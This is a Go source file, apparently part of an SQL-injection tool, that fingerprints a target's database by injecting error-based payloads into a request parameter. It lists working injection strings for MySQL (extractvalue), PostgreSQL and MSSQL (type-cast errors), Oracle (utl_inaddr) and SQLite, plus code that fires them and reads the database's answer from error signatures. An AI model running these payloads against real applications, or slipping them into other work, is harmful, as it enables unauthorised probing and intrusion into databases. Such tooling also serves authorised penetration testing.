package detect

import (
	"context"
	"regexp"
	"strings"

	"github.com/xqlmap/xqlmap/internal/target"
)

// fingerprintProbes are one dialect's worth of proof: a payload whose *error*
// text is only produced by that back end. They run through the confirmed channel,
// because the answer arrives as a database error rather than as data.
var fingerprintProbes = []struct {
	dbms    string
	payload string
}{
	{"MySQL", " AND extractvalue(1,concat(0x7e,(SELECT version())))-- -"},
	{"PostgreSQL", " AND 1=cast((SELECT version()) as int)-- -"},
	{"MSSQL", " AND 1=convert(int,(SELECT @@version))-- -"},
	{"Oracle", " AND 1=utl_inaddr.get_host_name((SELECT banner FROM v$version WHERE rownum=1))-- -"},
	{"SQLite", " AND 1=(SELECT sqlite_version()||1)-- -"},
}

// Fingerprint identifies the back end by asking each dialect a question only it
// can answer. It exists because banner sniffing is enough when a page leaks a
// framework header and useless when it does not — and a wrong default answer is
// what makes an extraction silently return nothing.
//
// Returns "" when nothing is proven; callers must then refuse to build SQL
// instead of assuming MySQL.
func (e *Engine) Fingerprint(ctx context.Context, t *target.Target, p target.Point) string {
	if e.Opts.DBMS != "" {
		return strings.ToLower(e.Opts.DBMS)
	}
	if got := e.ResolvedDBMS(); got != "" {
		return got
	}
	for _, pr := range fingerprintProbes {
		v := payloadWith(p.Value, pr.payload)
		r := e.fire(ctx, t, p, v)
		if r.Err != nil || len(r.Body) == 0 {
			continue
		}
		if d := fingerprintBody(r.Body); d != "" {
			e.SetDBMS(d)
			e.Log.Debugf("fingerprint: %s answers its own error dialect", d)
			return strings.ToLower(d)
		}
	}
	return ""
}

// payloadWith splices a dialect probe onto the original parameter value.
func payloadWith(orig, probe string) string { return orig + probe }

// fingerprintBody matches the error signature table the error-based engine uses,
// so a DBMS is never recognised by one code path and missed by another.
func fingerprintBody(body []byte) string {
	b := strings.ToLower(string(body))
	for _, sig := range errorSignatures {
		if sig.re.Match(body) {
			return sig.dbms
		}
	}
	// Python's sqlite3 and Node's better-sqlite3 phrase their errors differently
	// from the JVM/ODBC drivers covered above.
	if reSQLitePython.MatchString(b) {
		return "SQLite"
	}
	return ""
}

var reSQLitePython = regexp.MustCompile(`no such function:|no such column:|sql logic error|unrecognized token: "`)
